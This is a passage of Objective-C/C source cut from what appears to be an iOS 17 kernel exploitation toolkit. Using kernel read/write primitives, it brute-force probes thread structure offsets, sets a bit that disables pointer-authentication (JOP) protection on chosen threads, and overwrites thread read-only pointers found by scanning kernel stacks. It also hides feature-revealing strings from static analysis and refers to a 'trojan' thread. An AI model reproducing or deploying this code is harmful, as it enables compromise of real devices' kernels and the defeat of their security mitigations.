        return (kread32(threadAddr + off_thread_machine_flags) & g_RC_disableJopMask) != 0;
    }
    return false;
}

static bool rc_is_known_thread_slot(uint32_t off)
{
    uint32_t qoff = off & ~7U;
    return (off == off_thread_options ||
            qoff == (off_thread_machine_contextdata & ~7U) ||
            qoff == (off_thread_machine_upcb & ~7U) ||
            qoff == (off_thread_machine_kstackptr & ~7U) ||
            qoff == (off_thread_machine_rop_pid & ~7U) ||
            qoff == (off_thread_machine_jop_pid & ~7U) ||
            qoff == (off_thread_t_tro & ~7U) ||
            off == off_thread_ast ||
            qoff == (off_thread_guard_exc_info_code & ~7U) ||
            qoff == (off_thread_task_threads_next & ~7U) ||
            qoff == (off_thread_mutex_lck_mtx_data & ~7U) ||
            off == off_thread_ctid);
}

static bool rc_validate_machine_flags_slot(uint64_t selfThreadAddr, uint64_t selfThreadAddr2, uint32_t off, uint32_t mask)
{
    if (off < 0x40U || off >= 0x450U || (off & 3U) != 0 || mask == 0) {
        return false;
    }
    if (rc_is_known_thread_slot(off)) {
        return false;
    }
    if (!is_kaddr_valid(selfThreadAddr) || !is_kaddr_valid(selfThreadAddr2)) {
        return false;
    }
    uint64_t sq1 = kread64(selfThreadAddr + (off & ~7ULL));
    uint64_t sq2 = kread64(selfThreadAddr2 + (off & ~7ULL));
    if (is_kaddr_valid(sq1) || is_kaddr_valid(sq2)) {
        return false;
    }
    uint32_t sw1 = kread32(selfThreadAddr + off);
    uint32_t sw2 = kread32(selfThreadAddr2 + off);
    return ((sw1 & mask) == mask) && ((sw2 & mask) == mask);
}

static bool rc_try_restore_cached_machine_flags(uint64_t selfThreadAddr, uint64_t selfThreadAddr2, bool allowDefaults)
{
    if (g_RC_verifiedMachineFlagsOff != 0 &&
        rc_validate_machine_flags_slot(selfThreadAddr, selfThreadAddr2,
                                       g_RC_verifiedMachineFlagsOff,
                                       g_RC_verifiedMachineFlagsMask)) {
        off_thread_machine_flags = g_RC_verifiedMachineFlagsOff;
        g_RC_disableJopMask = g_RC_verifiedMachineFlagsMask;
        RC_BRIDGE_DIAG("mem=0x%x/%x", off_thread_machine_flags, g_RC_disableJopMask);
        RC_DIAG("iOS17 arm64 machine_flags mem-cache off=0x%x bit=0x%x",
                off_thread_machine_flags, g_RC_disableJopMask);
        return true;
    }
    if (!allowDefaults) {
        return false;
    }
    char osv[64];
    rc_current_os_version(osv, sizeof(osv));
    if (!osv[0]) {
        return false;
    }
    // Replace internal kernel flag defaults keys with neutral short tokens so zero feature hints appear in __cstring
    NSUserDefaults *ud = [NSUserDefaults standardUserDefaults];
    NSString *savedOsv = [ud stringForKey:@"md.mf.b"];
    NSInteger savedOff = [ud integerForKey:@"md.mf.o"];
    NSInteger savedMask = [ud integerForKey:@"md.mf.m"];
    if (!savedOsv || strcmp(savedOsv.UTF8String, osv) != 0 || savedOff <= 0 || savedMask <= 0) {
        return false;
    }
    uint32_t off = (uint32_t)savedOff;
    uint32_t mask = (uint32_t)savedMask;
    if (!rc_validate_machine_flags_slot(selfThreadAddr, selfThreadAddr2, off, mask)) {
        return false;
    }
    if (pac_probe_disable_user_jop_slot(off, mask) ||
        pac_probe_ios17_slot_with_mask(off, mask)) {
        if (!pac_remote_oracle_ready()) {
            off_thread_machine_flags = off;
            g_RC_disableJopMask = mask;
            g_RC_verifiedMachineFlagsOff = off;
            g_RC_verifiedMachineFlagsMask = mask;
        }
        RC_BRIDGE_DIAG("ud-oracle=0x%x/%x", off, mask);
        RC_DIAG("iOS17 arm64 oracle verified ud-cache off=0x%x bit=0x%x osv=%s",
                off, mask, osv);
        return true;
    }
    return false;
}

static void rc_commit_verified_machine_flags(void)
{
    if (off_thread_machine_flags == 0 || g_RC_disableJopMask == 0 || pac_remote_oracle_ready()) {
        return;
    }
    g_RC_verifiedMachineFlagsOff = off_thread_machine_flags;
    g_RC_verifiedMachineFlagsMask = g_RC_disableJopMask;
    char osv[64];
    rc_current_os_version(osv, sizeof(osv));
    if (!osv[0]) {
        return;
    }
    NSUserDefaults *ud = [NSUserDefaults standardUserDefaults];
    [ud setObject:[NSString stringWithUTF8String:osv] forKey:@"md.mf.b"];
    [ud setInteger:(NSInteger)off_thread_machine_flags forKey:@"md.mf.o"];
    [ud setInteger:(NSInteger)g_RC_disableJopMask forKey:@"md.mf.m"];
    [ud synchronize];
}

typedef struct {
    uint32_t off;
    uint32_t mask;
    uint32_t sw1;
    uint32_t sw2;
    uint32_t tw;
    int zeroMask;
    int zeroExact;
    bool nearJop;
    bool inCoreWindow;
    bool exactSelfMatch;
    bool allTargetMatch;
    bool majorityTargetZero;
} RcFlagsCand;

static bool rc_rank_cand_higher(const RcFlagsCand *a, const RcFlagsCand *b)
{
    if (a->inCoreWindow != b->inCoreWindow) return a->inCoreWindow;
    bool aCleanMask = (a->sw1 < 0x10000U && a->sw2 < 0x10000U && a->tw < 0x10000U);
    bool bCleanMask = (b->sw1 < 0x10000U && b->sw2 < 0x10000U && b->tw < 0x10000U);
    if (aCleanMask != bCleanMask) return aCleanMask;
    bool aBit0 = (a->mask == ARM_MACHINE_THREAD_DISABLE_USER_JOP_BIT);
    bool bBit0 = (b->mask == ARM_MACHINE_THREAD_DISABLE_USER_JOP_BIT);
    bool aNearBit0 = (a->nearJop && aBit0 && a->majorityTargetZero);
    bool bNearBit0 = (b->nearJop && bBit0 && b->majorityTargetZero);
    if (aNearBit0 != bNearBit0) return aNearBit0;
    if (a->allTargetMatch != b->allTargetMatch) return a->allTargetMatch;
    if (a->majorityTargetZero != b->majorityTargetZero) return a->majorityTargetZero;
    if (a->zeroExact != b->zeroExact) return a->zeroExact > b->zeroExact;
    if (a->nearJop != b->nearJop) return a->nearJop;
    if (aBit0 != bBit0) return aBit0;
    if (a->zeroMask != b->zeroMask) return a->zeroMask > b->zeroMask;
    if (a->exactSelfMatch != b->exactSelfMatch) return a->exactSelfMatch;
    bool aSmall = (a->sw1 < 0x100U && a->tw < 0x100U);
    bool bSmall = (b->sw1 < 0x100U && b->tw < 0x100U);
    if (aSmall != bSmall) return aSmall;
    if (a->off != b->off) return a->off < b->off;
    return a->mask < b->mask;
}

static void rc_sample_flag_mask(const uint64_t *sampledTargets, int nSampled,
                                uint32_t off, uint32_t sw1, uint32_t sw2, uint32_t mask,
                                bool *outKaddr, int *outZeroMask, int *outZeroExact)
{
    bool sampleKaddr = false;
    int zMask = 0;
    int eMask = 0;
    for (int ti = 0; ti < nSampled; ti++) {
        uint64_t tAddr = sampledTargets[ti];
        if (is_kaddr_valid(kread64(tAddr + (off & ~7ULL)))) {
            sampleKaddr = true;
            break;
        }
        uint32_t tVal = kread32(tAddr + off);
        if ((tVal & mask) == 0) {
            zMask++;
            if ((tVal & ~mask) == (sw1 & ~mask) ||
                (tVal & ~mask) == (sw2 & ~mask)) {
                eMask++;
            }
        }
    }
    *outKaddr = sampleKaddr;
    *outZeroMask = zMask;
    *outZeroExact = eMask;
}

static bool rc_prepare_ios17_pac_bridge(uint64_t selfThreadAddr, uint64_t selfThreadAddr2, uint64_t targetThreadAddr)
{
    if (terminus_is_active() || !gIsPACSupported || pac_is_local_active()) {
        return true;
    }
    if (pac_remote_oracle_ready() || off_thread_machine_flags != 0) {
        return true;
    }
    if (!is_kaddr_valid(selfThreadAddr) || !is_kaddr_valid(selfThreadAddr2) ||
        !is_kaddr_valid(targetThreadAddr)) {
        return false;
    }
    if (rc_try_restore_cached_machine_flags(selfThreadAddr, selfThreadAddr2, false)) {
        return true;
    }

    uint64_t targetThreadAddr2 = 0;
    if (off_thread_task_threads_next != 0) {
        uint64_t candNext = kread64(targetThreadAddr + off_thread_task_threads_next);
        if (is_kaddr_valid(candNext) && candNext != targetThreadAddr &&
            thread_get_task(candNext) == g_RC_taskAddr) {
            targetThreadAddr2 = candNext;
        }
    }

    uint64_t sampledTargets[32] = {0};
    int nSampled = 0;
    sampledTargets[nSampled++] = targetThreadAddr;
    if (targetThreadAddr2) {
        sampledTargets[nSampled++] = targetThreadAddr2;
    }
    NSArray<NSNumber *> *allTargetThreads = collect_all_task_threads(g_RC_taskAddr);
    NSUInteger totalAll = allTargetThreads.count;
    for (NSUInteger i = 0; i < totalAll && nSampled < 16; i++) {
        uint64_t addr = allTargetThreads[i].unsignedLongLongValue;
        if (!is_kaddr_valid(addr)) continue;
        bool dup = false;
        for (int k = 0; k < nSampled; k++) {
            if (sampledTargets[k] == addr) { dup = true; break; }
        }
        if (!dup) sampledTargets[nSampled++] = addr;
    }
    for (NSInteger i = (NSInteger)totalAll - 1; i >= 0 && nSampled < 32; i--) {
        uint64_t addr = allTargetThreads[(NSUInteger)i].unsignedLongLongValue;
        if (!is_kaddr_valid(addr)) continue;
        bool dup = false;
        for (int k = 0; k < nSampled; k++) {
            if (sampledTargets[k] == addr) { dup = true; break; }
        }
        if (!dup) sampledTargets[nSampled++] = addr;
    }

    char diagSummary[384];
    size_t dPos = 0;
    diagSummary[0] = '\0';

    RcFlagsCand cands[64];
    int nCands = 0;
    RcFlagsCand bit0Cands[16];
    int nBit0Cands = 0;
    RcFlagsCand singleCands[32];
    int nSingleCands = 0;
    int rawBit0Count = 0;

    bool hasJopOff = (off_thread_machine_jop_pid != 0 && off_thread_machine_jop_pid != 0xdeaddead);

    for (uint32_t off = 0x40U; off < 0x3E0U; off += 4U) {
        if (rc_is_known_thread_slot(off)) continue;
        uint64_t sq1 = kread64(selfThreadAddr + (off & ~7ULL));
        uint64_t sq2 = kread64(selfThreadAddr2 + (off & ~7ULL));
        uint64_t tq  = kread64(targetThreadAddr + (off & ~7ULL));
        if (is_kaddr_valid(sq1) || is_kaddr_valid(sq2) || is_kaddr_valid(tq)) continue;

        uint32_t sw1 = kread32(selfThreadAddr + off);
        uint32_t sw2 = kread32(selfThreadAddr2 + off);
        uint32_t tw  = kread32(targetThreadAddr + off);
        uint32_t commonSelf = sw1 & sw2;
        if (commonSelf == 0) continue;

        bool inCore = (off >= 0x74U && off < 0x280U);
        bool nearJop = hasJopOff && (off > off_thread_machine_jop_pid && off <= off_thread_machine_jop_pid + 0x40U);

        bool addedBit0 = false;
        if (inCore &&
            (commonSelf & ARM_MACHINE_THREAD_DISABLE_USER_JOP_BIT) != 0) {
            bool sampleKaddr = false;
            int zeroExact = 0;
            int zeroBit0 = 0;
            rc_sample_flag_mask(sampledTargets, nSampled, off, sw1, sw2,
                                ARM_MACHINE_THREAD_DISABLE_USER_JOP_BIT,
                                &sampleKaddr, &zeroBit0, &zeroExact);
            if (!sampleKaddr && zeroBit0 > 0) {
                rawBit0Count++;
                RcFlagsCand c = {
                    .off = off,
                    .mask = ARM_MACHINE_THREAD_DISABLE_USER_JOP_BIT,
                    .sw1 = sw1,
                    .sw2 = sw2,
                    .tw = tw,
                    .zeroMask = zeroBit0,
                    .zeroExact = zeroExact,
                    .nearJop = nearJop,
                    .inCoreWindow = inCore,
                    .exactSelfMatch = (sw1 == sw2),
                    .allTargetMatch = (zeroBit0 == nSampled),
                    .majorityTargetZero = (zeroBit0 * 2 >= nSampled),
                };
                if (nCands < 64) cands[nCands++] = c;
                if (zeroExact > 0 && nBit0Cands < 16) bit0Cands[nBit0Cands++] = c;
                addedBit0 = true;
            }
        }

        bool loggedSlot = false;
        uint32_t rem = commonSelf;
        bool slotKaddr = false;
        while (rem != 0) {
            uint32_t clearMask = rem & (~rem + 1U);
            rem &= ~clearMask;
            if (clearMask == 0) break;

            bool matchesTargetDiff = (commonSelf != tw && (sw1 & ~clearMask) == tw);
            bool sampleKaddr = false;
            int zMask = 0;
            int eMask = 0;
            rc_sample_flag_mask(sampledTargets, nSampled, off, sw1, sw2, clearMask,
                                &sampleKaddr, &zMask, &eMask);
            if (sampleKaddr) {
                slotKaddr = true;
                break;
            }
            if (zMask == 0) continue;

            bool majorityTargetZero = (zMask * 2 >= nSampled);
            if (!inCore && !majorityTargetZero && !matchesTargetDiff) continue;

            RcFlagsCand c = {
                .off = off,
                .mask = clearMask,
                .sw1 = sw1,
                .sw2 = sw2,
                .tw = tw,
                .zeroMask = zMask,
                .zeroExact = eMask,
                .nearJop = nearJop,
                .inCoreWindow = inCore,
                .exactSelfMatch = (sw1 == sw2),
                .allTargetMatch = (zMask == nSampled),
                .majorityTargetZero = majorityTargetZero,
            };
            if (majorityTargetZero && nSingleCands < 32) singleCands[nSingleCands++] = c;
            if (!(addedBit0 && clearMask == ARM_MACHINE_THREAD_DISABLE_USER_JOP_BIT) && nCands < 64) {
                cands[nCands++] = c;
            }
            if (inCore && (matchesTargetDiff || majorityTargetZero) &&
                !loggedSlot && dPos + 36 < sizeof(diagSummary)) {
                int n = snprintf(diagSummary + dPos, sizeof(diagSummary) - dPos,
                                 "%s0x%x:%x/%x/%x", dPos ? " " : "", off, sw1, sw2, tw);
                if (n > 0) dPos += (size_t)n;
                loggedSlot = true;
            }
        }
        if (slotKaddr) continue;

        uint32_t multiMask = commonSelf & ~tw;
        int multiPop = __builtin_popcount(multiMask);
        if (inCore && multiPop >= 2 && multiPop <= 6 && nCands < 64) {
            bool sampleKaddr = false;
            int zMask = 0;
            int eMask = 0;
            rc_sample_flag_mask(sampledTargets, nSampled, off, sw1, sw2, multiMask,
                                &sampleKaddr, &zMask, &eMask);
            if (!sampleKaddr && zMask * 2 >= nSampled) {
                RcFlagsCand mc = {
                    .off = off,
                    .mask = multiMask,
                    .sw1 = sw1,
                    .sw2 = sw2,
                    .tw = tw,
                    .zeroMask = zMask,
                    .zeroExact = eMask,
                    .nearJop = nearJop,
                    .inCoreWindow = inCore,
                    .exactSelfMatch = (sw1 == sw2),
                    .allTargetMatch = (zMask == nSampled),
                    .majorityTargetZero = true,
                };
                cands[nCands++] = mc;
                if (!loggedSlot && dPos + 36 < sizeof(diagSummary)) {
                    int n = snprintf(diagSummary + dPos, sizeof(diagSummary) - dPos,
                                     "%s0x%x:%x/%x/%x", dPos ? " " : "", off, sw1, sw2, tw);
                    if (n > 0) dPos += (size_t)n;
                    loggedSlot = true;
                }
            }
        }

        if (inCore && (commonSelf & ~tw) != 0 && !loggedSlot && dPos + 36 < sizeof(diagSummary)) {
            int n = snprintf(diagSummary + dPos, sizeof(diagSummary) - dPos,
                             "%s0x%x:%x/%x/%x", dPos ? " " : "", off, sw1, sw2, tw);
            if (n > 0) dPos += (size_t)n;
        }
    }

    for (int i = 1; i < nCands; i++) {
        RcFlagsCand key = cands[i];
        int j = i - 1;
        while (j >= 0 && rc_rank_cand_higher(&key, &cands[j])) {
            cands[j + 1] = cands[j];
            j--;
        }
        cands[j + 1] = key;
    }
    for (int i = 1; i < nBit0Cands; i++) {
        RcFlagsCand key = bit0Cands[i];
        int j = i - 1;
        while (j >= 0 && rc_rank_cand_higher(&key, &bit0Cands[j])) {
            bit0Cands[j + 1] = bit0Cands[j];
            j--;
        }
        bit0Cands[j + 1] = key;
    }
    for (int i = 1; i < nSingleCands; i++) {
        RcFlagsCand key = singleCands[i];
        int j = i - 1;
        while (j >= 0 && rc_rank_cand_higher(&key, &singleCands[j])) {
            singleCands[j + 1] = singleCands[j];
            j--;
        }
        singleCands[j + 1] = key;
    }

    uint32_t tssOffs[64] = {0};
    uint32_t tssMasks[64] = {0};
    int tssCount = 0;
    // Prefer verified nearJop/bit0 and all-target-clear bits that are clear on targetThreadAddr.
    for (int i = 0; i < nCands && tssCount < 64; i++) {
        if (__builtin_popcount(cands[i].mask) == 1 &&
            (cands[i].tw & cands[i].mask) == 0 &&
            (cands[i].allTargetMatch || (cands[i].nearJop && cands[i].majorityTargetZero))) {
            tssOffs[tssCount] = cands[i].off;
            tssMasks[tssCount] = cands[i].mask;
            tssCount++;
        }
    }

    char probeDiag[180];
    size_t pPos = 0;
    probeDiag[0] = '\0';

    uint32_t verifiedOff = 0;
    uint32_t verifiedMask = 0;
    if (tssCount > 0 &&
        pac_probe_disable_user_jop_candidates(tssOffs, tssMasks, tssCount, &verifiedOff, &verifiedMask)) {
        off_thread_machine_flags = verifiedOff;
        g_RC_disableJopMask = verifiedMask;
        g_RC_verifiedMachineFlagsOff = verifiedOff;
        g_RC_verifiedMachineFlagsMask = verifiedMask;
        RC_BRIDGE_DIAG("tss=0x%x/%x(n=%d)", verifiedOff, verifiedMask, tssCount);
        RC_DIAG("iOS17 arm64 XNU thread_set_state oracle active off=0x%x mask=0x%x (cand=%d)",
                verifiedOff, verifiedMask, tssCount);
        return true;
    }
    if (pac_last_probe_diag()[0] != '\0') {
        int m = snprintf(probeDiag + pPos, sizeof(probeDiag) - pPos, " %s", pac_last_probe_diag());
        if (m > 0) pPos += (size_t)m;
    }

    // Fallback sweep over every single-bit slot shared in selfThreadAddr & selfThreadAddr2
    // across [0x40..0x3E0), in case all sampled target threads already shared that bit.
    uint32_t tssAllOffs[256] = {0};
    uint32_t tssAllMasks[256] = {0};
    int tssAllCount = 0;
    for (uint32_t off = 0x40U; off < 0x3E0U && tssAllCount < 256; off += 4U) {
        if (rc_is_known_thread_slot(off)) continue;
        uint64_t sq1 = kread64(selfThreadAddr + (off & ~7ULL));
        uint64_t sq2 = kread64(selfThreadAddr2 + (off & ~7ULL));
        if (is_kaddr_valid(sq1) || is_kaddr_valid(sq2)) continue;
        uint32_t sw1 = kread32(selfThreadAddr + off);
        uint32_t sw2 = kread32(selfThreadAddr2 + off);
        uint32_t tw = kread32(targetThreadAddr + off);
        uint32_t common = (sw1 & sw2) & ~tw;
        if (common == 0 || sw1 >= 0x10000U || sw2 >= 0x10000U) continue;
        while (common != 0 && tssAllCount < 256) {
            uint32_t bit = common & (~common + 1U);
            common &= ~bit;
            bool dup = false;
            for (int k = 0; k < tssCount; k++) {
                if (tssOffs[k] == off && tssMasks[k] == bit) { dup = true; break; }
            }
            if (!dup) {
                tssAllOffs[tssAllCount] = off;
                tssAllMasks[tssAllCount] = bit;
                tssAllCount++;
            }
        }
    }
    if (tssAllCount > 0 &&
        pac_probe_disable_user_jop_candidates(tssAllOffs, tssAllMasks, tssAllCount, &verifiedOff, &verifiedMask)) {
        off_thread_machine_flags = verifiedOff;
        g_RC_disableJopMask = verifiedMask;
        g_RC_verifiedMachineFlagsOff = verifiedOff;
        g_RC_verifiedMachineFlagsMask = verifiedMask;
        RC_BRIDGE_DIAG("tss-all=0x%x/%x(n=%d)", verifiedOff, verifiedMask, tssAllCount);
        RC_DIAG("iOS17 arm64 XNU thread_set_state sweep active off=0x%x mask=0x%x (cand=%d)",
                verifiedOff, verifiedMask, tssAllCount);
        return true;
    }
    if (pPos < 140 && pac_last_probe_diag()[0] != '\0') {
        int m = snprintf(probeDiag + pPos, sizeof(probeDiag) - pPos,
                         "%s%s", pPos ? "," : " ", pac_last_probe_diag());
        if (m > 0) pPos += (size_t)m;
    }

    int oracleTries = 0;
    for (int i = 0; i < nCands && oracleTries < 6; i++) {
        const RcFlagsCand *c = &cands[i];
        oracleTries++;
        if (pac_probe_ios17_slot_with_mask(c->off, c->mask)) {
            RC_BRIDGE_DIAG("oracle=0x%x/%x(ex=%d/%d,z=%d/%d)",
                           c->off, c->mask, c->zeroExact, nSampled, c->zeroMask, nSampled);
            RC_DIAG("iOS17 arm64 PAC oracle active off=0x%x mask=0x%x (sw=0x%x ex=%d/%d z=%d)",
                    c->off, c->mask, c->sw1, c->zeroExact, nSampled, c->zeroMask);
            return true;
        }
        const char *pd = pac_last_probe_diag();
        if (pPos < 140 && pd[0] != '\0' && strstr(pd, ":m0=0x0") == NULL) {
            int m = snprintf(probeDiag + pPos, sizeof(probeDiag) - pPos,
                             "%s%s", pPos ? "," : " ", pd);
            if (m > 0) pPos += (size_t)m;
        }
    }

    if (rc_try_restore_cached_machine_flags(selfThreadAddr, selfThreadAddr2, true)) {
        return true;
    }

    RC_FAIL_DIAG("iOS17 PAC oracle failed (c=%d s=%d b0=%d%s%s%s)",
                 nCands, nSingleCands, nBit0Cands, probeDiag,
                 diagSummary[0] ? " d=" : "",
                 diagSummary[0] ? diagSummary : "");

    for (int i = 0; i < nCands && i < 4 && dPos + 40 < sizeof(diagSummary); i++) {
        int m = snprintf(diagSummary + dPos, sizeof(diagSummary) - dPos,
                         "%sc%d=0x%x:%x/%x(e%d/z%d)", dPos ? " " : "",
                         i, cands[i].off, cands[i].sw1, cands[i].tw,
                         cands[i].zeroExact, cands[i].zeroMask);
        if (m > 0) dPos += (size_t)m;
    }

    uint64_t sTro = thread_get_t_tro(selfThreadAddr);
    uint64_t tTro = thread_get_t_tro(targetThreadAddr);
    if (is_kaddr_valid(sTro) && is_kaddr_valid(tTro) && dPos + 24 < sizeof(diagSummary)) {
        int n = snprintf(diagSummary + dPos, sizeof(diagSummary) - dPos, " | tro:");
        if (n > 0) dPos += (size_t)n;
        for (uint32_t off = 0; off < 0x60U && dPos + 28 < sizeof(diagSummary); off += 4U) {
            uint64_t sq = kread64(sTro + (off & ~7ULL));
            uint64_t tq = kread64(tTro + (off & ~7ULL));
            if (is_kaddr_valid(sq) || is_kaddr_valid(tq)) continue;
            uint32_t sw = kread32(sTro + off);
            uint32_t tw = kread32(tTro + off);
            if (sw != tw && sw < 0x10000U && tw < 0x10000U) {
                int m = snprintf(diagSummary + dPos, sizeof(diagSummary) - dPos,
                                 " %x:%x/%x", off, sw, tw);
                if (m > 0) dPos += (size_t)m;
            }
        }
    }

    RC_DIAG("iOS17 PAC bridge unresolved (ctx=0x%x s=%d sb0=%d rb0=%d tN=%d%s %s)",
            off_thread_machine_contextdata, nSingleCands, nBit0Cands, rawBit0Count,
            nSampled, probeDiag, diagSummary);
    return false;
}

static bool rc_disable_user_jop(uint64_t threadAddr)
{
    if (off_thread_machine_flags == 0) {
        return true;
    }
    if (!terminus_is_active() && pac_remote_oracle_ready()) {
        return true;
    }
    if (!threadAddr || !is_kaddr_valid(threadAddr)) {
        return false;
    }
    if (off_thread_machine_flags == off_thread_machine_contextdata ||
        off_thread_machine_flags == off_thread_machine_upcb ||
        off_thread_machine_flags == off_thread_machine_kstackptr ||
        off_thread_machine_flags == off_thread_machine_rop_pid ||
        off_thread_machine_flags == off_thread_machine_jop_pid) {
        RC_DIAG("refusing disable_user_jop: flags=0x%x aliases another field",
                off_thread_machine_flags);
        return false;
    }
    uint64_t q = kread64(threadAddr + off_thread_machine_flags);
    if (is_kaddr_valid(q)) {
        RC_DIAG("refusing disable_user_jop: slot 0x%x holds kernel pointer 0x%llx",
                off_thread_machine_flags, (unsigned long long)q);
        return false;
    }
    uint32_t flags = (uint32_t)q;
    if (flags & g_RC_disableJopMask) {
        return true;
    }
    if (!terminus_is_active() || terminus_has_socket_carrier()) {
        kwrite32(threadAddr + off_thread_machine_flags, flags | g_RC_disableJopMask);
    } else {
        uint64_t desired = (q & ~0xffffffffULL) | (uint64_t)(flags | g_RC_disableJopMask);
        if (desired > q) {
            terminus_kmax64(threadAddr + off_thread_machine_flags, desired);
        } else {
            terminus_kwrite64_exact(threadAddr + off_thread_machine_flags, desired);
        }
    }
    uint32_t readback = kread32(threadAddr + off_thread_machine_flags);
    bool ok = (readback & g_RC_disableJopMask) != 0;
    RC_DIAG("disable_user_jop thread=0x%llx flags=0x%x->0x%x ok=%d",
            (unsigned long long)threadAddr, flags, readback, (int)ok);
    return ok;
}

static bool rc_patch_tro_slot(uint64_t slot, uint64_t dummyTro, uint64_t targetTro)
{
    if (!terminus_is_active() || terminus_has_socket_carrier()) {
        kwrite64(slot, targetTro);
        uint64_t now = kread64(slot);
        bool ok = (now == targetTro || terminus_canonicalize_ptr(now) == terminus_canonicalize_ptr(targetTro));
        if (!ok) {
            RC_DIAG("tro-slot socket readback mismatch slot=0x%llx got=0x%llx want=0x%llx",
                    (unsigned long long)slot, (unsigned long long)now, (unsigned long long)targetTro);
        }
        return ok;
    }
    if (terminus_kmax64(slot, dummyTro - 1) != 0) {
        RC_DIAG("tro-slot canary failed slot=0x%llx", (unsigned long long)slot);
        return false;
    }
    int wr = (targetTro > dummyTro)
        ? terminus_kmax64(slot, targetTro)
        : terminus_kwrite64_exact(slot, targetTro);
    if (wr != 0) {
        terminus_kmax64(slot, dummyTro);
        RC_DIAG("tro-slot write failed slot=0x%llx r=%d", (unsigned long long)slot, wr);
        return false;
    }
    uint64_t now = kread64(slot);
    return now == targetTro || terminus_canonicalize_ptr(now) == terminus_canonicalize_ptr(targetTro);
}

static void rc_clear_in_mach_exception_on(uint64_t addr)
{
    if (!is_kaddr_valid(addr) || off_thread_options == 0) return;
    uint64_t alignedQ = kread64((addr + off_thread_options) & ~7ULL);
    if (is_kaddr_valid(alignedQ) ||
        ((alignedQ & 0x3fffULL) == 0 && (alignedQ >> 32) != 0 &&
         is_kaddr_valid(terminus_canonicalize_ptr(alignedQ)))) {
        RC_DIAG("refusing clear_in_mach_exception: off=0x%x overlaps kernel pointer 0x%llx",
                off_thread_options, (unsigned long long)alignedQ);
        return;
    }
    if (!terminus_has_socket_carrier()) {
        uint64_t q = kread64(addr + off_thread_options);
        if (!(q & TH_IN_MACH_EXCEPTION_BIT)) return;
        uint64_t desired = (q & 0xffffULL) & ~(uint64_t)TH_IN_MACH_EXCEPTION_BIT;
        if (terminus_kwrite64_exact(addr + off_thread_options, 0) == 0) {
            terminus_kmax64(addr + off_thread_options, (1ULL << 32) | desired);
        }
        return;
    }
    uint16_t options = thread_get_options(addr);
    if (options & TH_IN_MACH_EXCEPTION_BIT) {
        thread_set_options(addr, (uint16_t)(options & ~TH_IN_MACH_EXCEPTION_BIT));
    }
}

static void rc_prepare_exception_reply(uint64_t threadAddr)
{
    if (!terminus_is_active() || off_thread_options == 0) {
        return;
    }
    if (g_RC_creatingExtraThread && !g_RC_originalThreadOnly &&
        is_kaddr_valid(g_RC_callThreadAddr) && threadAddr == g_RC_callThreadAddr) {
        rc_clear_in_mach_exception_on(threadAddr);
        return;
    }
    uint64_t seen[16];
    int n = 0;
    uint64_t roots[3] = { threadAddr, g_RC_trojanThreadAddr, g_RC_callThreadAddr };
    for (int i = 0; i < 3; i++) {
        uint64_t a = roots[i];
        if (!is_kaddr_valid(a)) continue;
        bool dup = false;
        for (int j = 0; j < n; j++) {
            if (seen[j] == a) { dup = true; break; }
        }
        if (!dup && n < 16) seen[n++] = a;
    }
    for (NSNumber *num in g_RC_threadList) {
        if (n >= 16) break;
        uint64_t a = num.unsignedLongLongValue;
        if (!is_kaddr_valid(a)) continue;
        bool dup = false;
        for (int j = 0; j < n; j++) {
            if (seen[j] == a) { dup = true; break; }
        }
        if (!dup) seen[n++] = a;
    }
    for (int i = 0; i < n; i++) {
        rc_clear_in_mach_exception_on(seen[i]);
    }
}

static uint64_t rc_find_tro_slot_terminus(uint64_t kstack,
                                          uint64_t kernelSP,
                                          uint64_t needleTro,
                                          uint64_t expectMask,
                                          int *outPath)
{
    if (outPath) *outPath = 0;
    uint64_t canonNeedle = terminus_canonicalize_ptr(needleTro);
    bool (^troMatches)(uint64_t) = ^bool(uint64_t val) {
        return val == needleTro || (val != 0 && terminus_canonicalize_ptr(val) == canonNeedle);
    };

    // 1. Exact kernelcache post-lock LR + fp + spillFromFP stack scan.
    const uint64_t wantedLR = terminus_tro_lock_return();
    const uint64_t canonWantedLR = terminus_canonicalize_ptr(wantedLR);
    const int32_t spillFromFP = terminus_tro_spill_from_fp();
    const uint64_t stackSize = 0x4000ULL;
    const uint64_t stackBase = kstack & ~(stackSize - 1ULL);
    const uint64_t stackEnd = stackBase + stackSize;
    unsigned retMatches = 0;
    unsigned lrHits = 0;
    if (wantedLR && spillFromFP != 0 &&
        kernelSP >= stackBase && kernelSP < kstack && kstack < stackEnd &&
        (kernelSP & 7ULL) == 0 && (kstack & 7ULL) == 0) {
        size_t span = (size_t)(stackEnd - kernelSP);
        if (span >= 0x80 && span <= stackSize) {
            uint8_t stackBuf[0x4000];
            kreadbuf(kernelSP, stackBuf, span);
            uint64_t retSlot = 0;
            for (size_t off = 8; off + 8 <= span; off += 8) {
                uint64_t val = 0;
                memcpy(&val, stackBuf + off, sizeof(val));
                if (terminus_canonicalize_ptr(val) != canonWantedLR) continue;
                lrHits++;
                uint64_t fp = kernelSP + off - 8;
                uint64_t slot = (uint64_t)((int64_t)fp + spillFromFP);
                if (slot < kernelSP || slot + 8 > stackEnd || (slot & 7ULL) != 0) continue;
                uint64_t spilled = 0;
                memcpy(&spilled, stackBuf + (size_t)(slot - kernelSP), sizeof(spilled));
                if (!troMatches(spilled)) continue;
                retSlot = slot;
                retMatches++;
            }
            if (retMatches == 1 && retSlot) {
                if (outPath) *outPath = 1;
                return retSlot;
            }
            RC_DIAG("tro-find step1 miss lr=0x%llx spill=%d lrHits=%u retMatches=%u sp=0x%llx ks=0x%llx",
                    (unsigned long long)canonWantedLR, spillFromFP, lrHits, retMatches,
                    (unsigned long long)kernelSP, (unsigned long long)kstack);
        }
    }

    if (expectMask == 0) {
        return 0;
    }

    // 2. Linked FP chain walk using runtime spill offset (default -0x48).
    const int32_t fpDelta = (spillFromFP != 0) ? spillFromFP : -0x48;
    uint64_t fp = terminus_canonicalize_ptr(kread64(kstack + 0x50));
    for (int depth = 0; depth < 20 && is_kaddr_valid(fp) && fp > kernelSP && fp < stackEnd; depth++) {
        uint64_t candidate = (uint64_t)((int64_t)fp + fpDelta);
        if (is_kaddr_valid(candidate) && troMatches(kread64(candidate))) {
            if (outPath) *outPath = 2;
            return candidate;
        }
        uint64_t nextFP = terminus_canonicalize_ptr(kread64(fp));
        if (nextFP == fp) break;
        fp = nextFP;
    }

    // 3. Bounded SP scan fallback requiring nearby argument verification.
    uint64_t scanStart = (kernelSP > 0x40) ? (kernelSP - 0x40) : kernelSP;
    uint64_t scanEnd = kernelSP + 0x240;
    for (uint64_t addr = scanStart; addr < scanEnd; addr += 8) {
        if (!is_kaddr_valid(addr)) continue;
        uint64_t v = kread64(addr);
        if (troMatches(v)) {
